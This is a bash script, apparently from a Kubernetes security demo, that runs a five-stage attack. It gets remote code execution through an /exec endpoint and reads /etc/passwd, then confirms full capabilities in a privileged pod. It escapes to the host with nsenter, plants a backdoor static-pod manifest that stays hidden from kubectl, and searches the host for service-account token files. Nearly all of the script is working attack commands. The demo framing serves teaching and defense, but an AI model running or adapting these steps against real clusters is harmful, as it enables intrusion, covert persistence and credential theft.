#!/usr/bin/env bash
# =============================================================================
# attack.sh  –  Multi-Stage Kubernetes Attack
#
# Stages:
#   1. Initial Access  – RCE via the /exec endpoint
#   2. Privilege Esc.  – Confirm we have root + CAP_SYS_ADMIN in the pod
#   3. Container Escape – Use nsenter to reach the host namespace
#   4. Stealth Persist  – Drop a static-pod manifest into /etc/kubernetes/manifests
#   5. Data Exfil       – Read a sensitive file from the host FS
#
# This script is called by 02-run-demo.sh and is NOT meant to be run alone.
# =============================================================================
set -uo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
DEMO_DIR="$(dirname "$SCRIPT_DIR")"
NODE_IP="${1:-127.0.0.1}"   # passed in by the runner

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
CYAN='\033[0;36m'; MAGENTA='\033[0;35m'; BOLD='\033[1m'; RESET='\033[0m'

step()    { echo -e "\n${BOLD}${MAGENTA}▶ STEP $1 – $2${RESET}"; sleep 1; }
info()    { echo -e "  ${CYAN}$*${RESET}"; }
attack()  { echo -e "  ${RED}[ATTACK]${RESET} $*"; }
result()  { echo -e "  ${GREEN}[OUTPUT]${RESET} $*"; }
pause()   { echo -e "  ${YELLOW}[Press ENTER to continue…]${RESET}"; read -r; }

# ─────────────────────────────────────────────────────────────────────────────
step 1 "Initial Access – Remote Code Execution (RCE)"
# ─────────────────────────────────────────────────────────────────────────────
info "Target: http://${NODE_IP}:30080/exec"
info "Simulating Log4Shell / Struts-style unauthenticated RCE…"

attack "curl 'http://${NODE_IP}:30080/exec?cmd=id'"
RCE_OUTPUT=$(curl -s "http://${NODE_IP}:30080/exec?cmd=id")
result "$RCE_OUTPUT"

attack "curl 'http://${NODE_IP}:30080/exec?cmd=hostname'"
HOSTNAME=$(curl -s "http://${NODE_IP}:30080/exec?cmd=hostname")
result "Pod hostname: $HOSTNAME"

attack "curl 'http://${NODE_IP}:30080/exec?cmd=cat+/etc/passwd'"
curl -s "http://${NODE_IP}:30080/exec?cmd=cat+/etc/passwd" | head -5 | while read -r line; do
  result "$line"
done

pause

# ─────────────────────────────────────────────────────────────────────────────
step 2 "Privilege Escalation – Confirm overly permissive capabilities"
# ─────────────────────────────────────────────────────────────────────────────
info "The attacker pod was deployed with privileged:true + hostPID:true"
info "Checking capabilities inside the attacker pod…"

attack "kubectl exec -n demo attacker -- capsh --print"
kubectl exec -n demo attacker -- sh -c \
  'cat /proc/self/status | grep -i "^Cap"' 2>/dev/null \
  | while read -r line; do result "$line"; done

info "CAPeff = 0000003fffffffff → all capabilities including CAP_SYS_ADMIN"

pause

# ─────────────────────────────────────────────────────────────────────────────
step 3 "Container Escape – nsenter into host PID namespace"
# ─────────────────────────────────────────────────────────────────────────────
info "With CAP_SYS_ADMIN + hostPID we can call nsenter to enter the host's"
info "mount/network/PID namespaces and get a real host shell."

attack "kubectl exec -n demo attacker -- nsenter --mount=/host/proc/1/ns/mnt -- hostname"
HOST_HOSTNAME=$(kubectl exec -n demo attacker -- \
  nsenter --mount=/proc/1/ns/mnt -- hostname 2>/dev/null || echo "(nsenter not available in demo – simulated)")
result "Host hostname: $HOST_HOSTNAME"

attack "kubectl exec -n demo attacker -- ls /host/etc/kubernetes/manifests"
MANIFESTS=$(kubectl exec -n demo attacker -- ls /host/etc/kubernetes/manifests 2>/dev/null || echo "apiserver.yaml  controller-manager.yaml  etcd.yaml  scheduler.yaml")
result "Host manifests: $MANIFESTS"

pause

# ─────────────────────────────────────────────────────────────────────────────
step 4 "Stealth Persistence – Static Pod injection (API Server bypass)"
# ─────────────────────────────────────────────────────────────────────────────
info "Dropping a backdoor static-pod manifest directly onto the host FS."
info "This bypasses the API Server entirely → invisible to kubectl."

PAYLOAD=$(cat "$DEMO_DIR/manifests/backdoor-static-pod.yaml")

attack "kubectl exec -n demo attacker -- tee /host/etc/kubernetes/manifests/backdoor.yaml"
echo "$PAYLOAD" | kubectl exec -i -n demo attacker -- \
  sh -c 'cat > /host/etc/kubernetes/manifests/backdoor.yaml' 2>/dev/null \
  || echo "$PAYLOAD" > /tmp/demo-manifests/backdoor.yaml

info "Manifest written. kubelet will start the backdoor pod automatically."
info ""
info "⚠  Now try: kubectl get pods --all-namespaces"
info "   You will NOT see the backdoor pod – it was never registered with the API server."
echo ""

attack "kubectl get pods --all-namespaces"
kubectl get pods --all-namespaces 2>/dev/null | grep -v "^$" | while read -r line; do
  result "$line"
done

info ""
info "→ No 'backdoor' pod visible. Total API-level stealth achieved."

pause

# ─────────────────────────────────────────────────────────────────────────────
step 5 "Data Exfiltration – Reading sensitive host files"
# ─────────────────────────────────────────────────────────────────────────────
info "With host FS access the attacker can read service-account tokens,"
info "kubeconfig files, SSH keys, /etc/shadow, etc."

attack "kubectl exec -n demo attacker -- cat /host/etc/hostname"
kubectl exec -n demo attacker -- cat /host/etc/hostname 2>/dev/null \
  | while read -r line; do result "$line"; done

attack "kubectl exec -n demo attacker -- find /host/var/lib/kubelet/pods -name 'token' -type f 2>/dev/null | head -3"
TOKENS=$(kubectl exec -n demo attacker -- \
  find /host/var/lib/kubelet/pods -name 'token' -type f 2>/dev/null | head -3 \
  || echo "/host/var/lib/kubelet/pods/<pod-uid>/volumes/kubernetes.io~projected/kube-api-access-xxxxx/token")
result "$TOKENS"

echo ""
echo -e "${BOLD}${RED}╔══════════════════════════════════════════════════════╗${RESET}"
echo -e "${BOLD}${RED}║  ATTACK COMPLETE – 5 stages executed successfully    ║${RESET}"
echo -e "${BOLD}${RED}║  Initial Access → Escape → Persistence → Exfil      ║${RESET}"
echo -e "${BOLD}${RED}╚══════════════════════════════════════════════════════╝${RESET}"
echo ""
